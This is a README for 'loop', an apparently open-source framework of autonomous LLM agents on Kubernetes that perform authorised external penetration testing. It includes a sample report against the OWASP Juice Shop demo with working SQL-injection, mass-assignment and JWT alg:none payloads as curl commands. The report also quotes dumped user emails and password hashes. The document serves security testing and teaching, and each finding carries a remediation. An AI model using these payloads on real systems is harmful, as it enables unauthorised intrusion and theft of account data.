# loop

<img src="media/logo.png" width="300" alt="loop logo">   

<br/>

[![e2e](https://github.com/R3DRUN3/loop/actions/workflows/e2e.yml/badge.svg)](https://github.com/R3DRUN3/loop/actions/workflows/e2e.yml) [![release](https://github.com/R3DRUN3/loop/actions/workflows/release.yml/badge.svg)](https://github.com/R3DRUN3/loop/actions/workflows/release.yml)
[![Latest Release](https://img.shields.io/github/v/release/r3drun3/loop?logo=github)](https://github.com/r3drun3/loop/releases/latest)   
 ![Kubernetes](https://img.shields.io/badge/Kubernetes-%3E%3D1.37-326ce5) ![Red Team Badge](https://img.shields.io/badge/Team-Red-red)  [![License: Unlicense](https://img.shields.io/badge/license-Unlicense-blue.svg)](http://unlicense.org/)


 

**A Kubernetes-native Agentic Offensive Framework.**

<br/>


Hand loop a goal. A planner and a pool of workers (LLM agents running on your cluster) explore
the problem, take actions and write back every observation and finding to a
shared graph.  
The loop runs itself: it decides what to do
next, fans work out to parallel sandboxed workers, tracks a token budget, and stops when the goal is
met or exhausted.  


> [!Note]  
> Loop is an experiment aimed at envisioning what the next generation of autonomous, cloud-native security platforms might look like.  
> It is primarily designed as a backend engine that exposes APIs, allowing teams to integrate programmatically and build their own security assessment workflows.  
> The provided scripts serve as examples of how to deploy the required resources and interact with the platform's APIs.  

loop is built on [kagent](https://kagent.dev) and its gVisor agent substrate, so the
agents that touch the outside world run sandboxed, and anything they read back is treated as
untrusted data.  


> [!WARNING]  
> Loop is currently in the early stages of development.  
> Its functionality has been tested end-to-end on a local k3s v1.37 + kagent 1.0.2 cluster, as well as on an [eks cluster](./infra/eks/).    
> However, the software may still contain bugs, and the architecture might be subjected to change as development progresses.   
> See [docs/status.md](docs/status.md) for exactly what is and isn't proven.


---

## Why loop

- **Autonomous.** You give a goal, not a script. The engine wakes the planner on graph changes,
  the planner dispatches intents, workers execute them in parallel, and the loop terminates on a
  reasoned verdict or a token budget.  
- **Kubernetes-native.** Everything is a manifest. Agents, memory, tools and the engine are pods and
  CRDs; scaling workers is one env var; the whole system installs with four scripts.
- **Domain-agnostic.** The planner, shared memory and engine never change. To retarget loop at a
  new problem you swap only the **worker's tools and prompt**. The shipped worker does authorized
  external security assessment and web recon; the same loop fits any "investigate a space and
  report what matters" task.
- **Model-agnostic.** The LLM is a kagent `ModelConfig`. Point it at Azure AI Foundry (default), OpenAI,
  Anthropic, or a local model without touching code.  
- **Safe by construction.** Least-privilege planner/worker split, lease-guarded writes,
  evidence-required findings, gVisor-sandboxed workers, and tools that only reach **external**
  targets (never the cluster loop runs in). See [docs/security.md](docs/security.md).



## Architecture at a glance

```mermaid
flowchart LR
    U[User goal] --> E[loop-engine]
    E -- wakes on graph change --> P[planner agent]
    P -- add_intent --> G[(graphd<br/>shared graph)]
    E -- claim + lease --> W[worker agents<br/>gVisor sandbox]
    W -- facts / findings --> G
    W -- MCP --> T[tool servers<br/>fetchd · scand · reconsd]
    T -- public hosts only --> X((external targets))
    G -- overview / coverage --> P
    E -- budget / termination --> U
```

- **`graphd`** is the shared memory: asset graph, exploration graph (goal/intent/fact/finding),
  anchors and a coverage ledger, on SQLite (one replica) or Postgres (several). Also the engine's
  work queue.
- **`loop-engine`** is event-driven orchestrator: debounce, claim intents to workers with leases,
  token budget, termination.
- **planner / worker** are kagent agents with disjoint, least-privilege toolsets.
- **tool servers** are normal pods exposing MCP tools (web fetch, nmap, ProjectDiscovery recon,
  and optional Tavily web search for CVE/advisory research)
  that run *outside* the sandbox so workers can reach any public host while staying contained.
  Private, in-cluster and cloud-metadata addresses are refused (`netguard` + a NetworkPolicy).

Full details in [docs/architecture.md](docs/architecture.md).

## Quickstart  

You can test this right now on a local k3s cluster.  

**Prerequisites:** `docker`, `k3d`, `kubectl`, the `kagent` CLI, `envsubst` (gettext), and a
`python3` venv for the offline tests.  

> [!TIP]  
> First deployment from scratch will take several minutes (especially the kagent installation), go touch grass in the meanwhile!  

```bash
cp .env.example .env            # fill FOUNDRY_* (or your model), keep FLAVOR=k3d and change all required env vars.

scripts/00-cluster.sh            # create k3d on k3s >= 1.37 (+ tmpfs for the substrate)
scripts/10-kagent.sh             # install kagent + Agent Substrate
scripts/20-model.sh              # ModelConfig + API-key Secret
scripts/30-deploy.sh             # build images, load, deploy loop (= 30-deploy.sh k3d)
```  

Run a task:  
```bash
scripts/run-task.sh "I acquired authorisation for a Web Application Penetration testing against https://demo.owasp-juice.shop/#/. This is a new instance of juice shop, do not rely on information gathered during your training as this contains new vulnerabilities. Produce a professional report, every finding should have these sections: name, severity, description, poc (with detailed, reproducible commands), remediation. Do not stop until you find at least 7 confirmed vulnerabilities"
```  

To confine a run to an authorized scope, pass `--scope` (space or comma separated hosts,
`*.wildcards`, IPs or CIDRs); every tool is then restricted to it. With no scope, the only bound is
loop's external-only rule.  
```bash
scripts/run-task.sh --scope "demo.owasp-juice.shop *.owasp-juice.shop" "<goal>"
```  

Port forward kagent UI and observe progress:  
```bash
kubectl port-forward -n kagent svc/kagent-ui 8080:8080
```  

![pt1](./media/pt1.png)  

Here you can also observe all the MCP tools (pods) that are available to the workers:  
![mcp](./media/mcp.png)  

<br/>

Watch findings land **while the task runs**: they don't wait for the final report.  
`run-task.sh` prints the task id; tail its findings live with:   
```bash
scripts/findings.sh <TID>        # structured, severity-ordered, terminal-safe; exits when the task ends
scripts/stop-task.sh <TID>       # stop a task (or --all); findings so far are kept
scripts/attach.sh  <TID>         # re-follow a task already started; saves the full report to a file
```  
Both wrap the `GET /api/tasks/<TID>/findings` endpoint (structured JSON, no raw evidence bytes) so
you never have to wait for, or page through, the full report just to see what's been found so far.  

<br/>


Report example (cropped), obtained from the `/api/tasks/$TID/report` API (append `?format=json`
for the same report as structured JSON):  
```txt
### [CRITICAL] SQL Injection Authentication Bypass on /rest/user/login  (unverified, evidence grounded)
Assets: endpoint:POST /rest/user/login, host:demo.owasp-juice.shop

Authentication bypass via SQL injection in the email field of POST /rest/user/login. Payload `' OR 1=1--` (and `admin@juice-sh.op'--`) in the JSON `email`   
field causes the login query to match the first user (id 1, admin@juice-sh.op) and returns a valid signed admin JWT, granting full administrative access   without valid credentials.  
PoC: `curl -s -X POST https://demo.owasp-juice.shop/rest/user/login -H 'Content-Type: application/json' -d '{"email":"'\\'' OR 1=1--","password":"x"}'`   returns authentication.token and umail admin@juice-sh.op.  
The returned JWT also discloses the admin password hash. Remediation: use parameterized/ORM queries (Sequelize bind parameters) for authentication lookups; never concatenate user input into SQL; add generic error handling so distinct DB errors are not leaked.

Evidence (2/2 grounded in recorded tool output):
> "body": "{\"authentication\":{\"token\":\"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJkYXRhIjp7ImlkIjoxLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiYWRtaW5AanVpY2Utc2gub3Ai
> "umail\":\"admin@juice-sh.op\"}}

### [CRITICAL] UNION-based SQL Injection in product search (q parameter) — full database read  (unverified, evidence grounded)
Assets: host:demo.owasp-juice.shop

The `q` parameter of GET /rest/products/search is concatenated into a SQLite query without sanitization. A crafted payload breaks out of the query and a   UNION SELECT dumps the entire Users table (all 33 emails and MD5 password hashes), and the same technique can read any table. An error-based confirmation   leaks the DB engine: payload `qwerty'))UNION SELECT 1,...,9--` yields HTTP 500 "SQLITE_ERROR: SELECTs to the left and right of UNION do not have the same   number of result columns". Remediation: use parameterized queries / prepared statements for the search, validate the `q` parameter, disable verbose SQLite  
errors in production, and re-hash stored passwords with a slow algorithm (bcrypt/argon2).  
\n\nReproduction:\ncurl -s 'https://demo.owasp-juice.shop/rest/products/search?q=qwerty%27%29%29UNION%20SELECT%20id,email,password,4,5,6,7,8,9,10%20FROM%20Users--'

Evidence (4/4 grounded in recorded tool output):
> SQLITE_ERROR: SELECTs to the left and right of UNION do not have the same number of result columns
> {"status":"success","data":[{"id":1,"name":"admin@juice-sh.op","description":"0192023a7bbd73250516f069df18b500"
> {"id":2,"name":"jim@juice-sh.op","description":"8b8c039f78b8e5601b3c28ae5e85a370"
> {"id":5,"name":"ciso@juice-sh.op","description":"861917d5fa5f1172f931dc700d81a8fb"

### [CRITICAL] Privilege escalation via mass assignment on POST /api/Users/ (role=admin)  (unverified, evidence grounded)
Assets: user:massassign-admin-try, endpoint:POST /api/Users/

Name: Privilege escalation via mass assignment on user registration (role=admin).

Description: The POST /api/Users/ registration endpoint binds the entire client-supplied JSON object to the new User model without an allow-list  
(Sequelize mass-assignment). Supplying "role":"admin" (an admin-only attribute) causes the server to create a fully privileged admin account.  
The resulting account's JWT claims "role":"admin" and is authorized against admin-only endpoints such as GET /api/Users/  
(which returns the whole user directory incl. deluxeTokens). Any anonymous visitor can therefore self-register as a global administrator, fully compromising the application.

PoC (reproducible):
1) Create a privileged account:
curl -s -X POST https://demo.owasp-juice.shop/api/Users/ -H 'Content-Type: application/json' \
  -d '{"email":"massassign-admin-try@testmail.example.com","password":"MassAssign123!","passwordRepeat":"MassAssign123!","role":"admin"}'
Response: HTTP/1.1 201 Created, Location: /api/Users/41
  {"status":"success","data":{"username":"","deluxeToken":"","lastLoginIp":"0.0.0.0","profileImage":"/assets/public/images/uploads/defaultAdmin.png","isActive":true,"id":41,"email":"massassign-admin-try@testmail.example.com","role":"admin",...}}

2) Log in to obtain the admin JWT:
curl -s -X POST https://demo.owasp-juice.shop/rest/user/login -H 'Content-Type: application/json' \
  -d '{"email":"massassign-admin-try@testmail.example.com","password":"MassAssign123!"}'
The returned token's payload decodes to {"data":{...,"role":"admin",...},"bid":14}.

3) Prove admin access to an admin-only resource:
curl -s https://demo.owasp-juice.shop/api/Users/ -H 'Authorization: Bearer <token-from-step-2>'
Response: HTTP/1.1 200 OK returning every user record (id, email, role, deluxeToken, ...).

Remediation: Never bind the raw request body to the persistence model. Explicitly allow-list the fields accepted at registration (email, password, passwordRepeat only)  
and set role/profileImage/isActive server-side. Enforce a server-side authorization check that only an existing admin may assign elevated roles, and  
validate/ignore any client-supplied role. Use DTO/whitelist (e.g. Sequelize `fields:` option) so unexpected properties are dropped.

Evidence (3/3 grounded in recorded tool output):
> "role":"admin"
> "id":41,"email":"massassign-admin-try@testmail.example.com","role":"admin"
> "profileImage":"/assets/public/images/uploads/defaultAdmin.png"

### [CRITICAL] JWT alg:none signature bypass (CONFIRMED)  (unverified, evidence grounded)
Assets: endpoint:GET /api/Users, host:demo.owasp-juice.shop

finding_d2fe0da7ff CONFIRMED. The JWT verification accepts an unsigned "alg":"none" token, granting access to protected endpoints.  
PoC: curl -s https://demo.owasp-juice.shop/api/Users -H 'Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0.  eyJkYXRhIjp7ImlkIjoxLCJlbWFpbCI6ImFkbWluQGp1aWNlLXNoLm9wIiwicm9sZSI6ImFkbWluIn19.' returns 200 + full user list; no token returns 401. Remediation: enforce an RS256-only algorithm allow-list and reject tokens with alg none or missing signatures.

Evidence (4/4 grounded in recorded tool output):
> eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0
> "email":"admin@juice-sh.op","role":"admin"
> "status":"success","data":[{"id":1,"username":""
> UnauthorizedError: No Authorization header was found

### [CRITICAL] UNION-based SQL injection in product search (CONFIRMED)  (unverified, evidence grounded)
Assets: host:demo.owasp-juice.shop

finding_e5fdb2593b CONFIRMED. Product search is UNION-injectable, allowing exfiltration of the entire Users table. PoC: curl -s 'https://demo.owasp-juice.shop/rest/products/search?q=qwerty%27%29%29UNION%20SELECT%201,email,3,4,5,6,7,8,9,10%20FROM%20Users--'. Returns all user emails. Remediation: parameterize the search query and never interpolate the q parameter into SQL.

Evidence (3/3 grounded in recorded tool output):
> "name":"CASEUSER_zz9917@example.com"
> "name":"admin@juice-sh.op"
> "name":"jim@juice-sh.op"
```  



A clean rebuild is just those four scripts in order.  
Offline tests need no cluster or LLM:

```bash
python3 -m venv .venv && . .venv/bin/activate && pip install -r app/requirements.txt pyyaml
python tests/e2e.py              # must print ALL PASS
```

## Deploy on any Kubernetes

Only `scripts/00-cluster.sh` is k3d-specific. Everything loop ships is flavor-neutral;
`scripts/30-deploy.sh <flavor>` adapts image delivery and per-flavor patches:

| flavor | image delivery |
|---|---|
| `k3d` (default) | `k3d image import` |
| `kind` | `kind load docker-image` |
| `minikube` | `minikube image load` |
| `cloud` (EKS/AKS/GKE/upstream) | `docker push $IMAGE_REGISTRY` |
| `openshift` | `docker push $IMAGE_REGISTRY` + SCCs |

Bring your own cluster (k8s >= 1.37 with kagent installed), then run `20`/`30` against it. See
[docs/deployment.md](docs/deployment.md) for the full matrix and the honest portability caveats.

## Use cases

loop is not a single-purpose tool. Some things it already does or is built to do:

- **Authorized external security assessment**: nmap scanning (`scand`) and recon
  (`reconsd`: subfinder, httpx, wafw00f WAF/CDN detection, katana, nuclei + ffuf content discovery) through sandbox-external tool pods. See
  [docs/tools.md](docs/tools.md) and the scope/authorization rules in
  [docs/security.md](docs/security.md).
- **Web investigation**: reach and analyze any public host via `fetchd`.
- **Your domain**: point the worker at a Jira, a repo, a data warehouse, a ticketing system: add a
  `RemoteMCPServer`, edit the worker prompt, done. See [docs/extending.md](docs/extending.md).

## Documentation

| Doc | What's in it |
|---|---|
| [Architecture](docs/architecture.md) | Components, data model, control flow, ARTEX mapping, engine knobs |
| [Deployment](docs/deployment.md) | Scripts, flavors, the tmpfs requirement, BYO cluster, caveats |
| [Useful commands](docs/commands.md) | Testing & monitoring the infra: health checks, logs, the control API, troubleshooting |
| [Tools & networking](docs/tools.md) | The out-of-sandbox MCP pattern, egress model, fetchd/scand/reconsd |
| [Security model](docs/security.md) | Trust boundaries, leases, evidence, least privilege, authorization |
| [Extending loop](docs/extending.md) | Retarget to a new domain; add tool servers; swap models |
| [Status & limitations](docs/status.md) | What is verified, what isn't, known constraints |

## Repository layout

```
app/loopkit/     graphd, engine, agents' MCP tool servers (fetchd/scand/reconsd), store, a2a client
deploy/          numbered manifests (10 model → 40 engine) + flavors/ overlays
scripts/         00-cluster · 10-kagent · 20-model · 30-deploy · run-task
tests/           e2e.py (graph + engine against a fake kagent), fake_kagent.py
docs/            architecture and technical docs
```

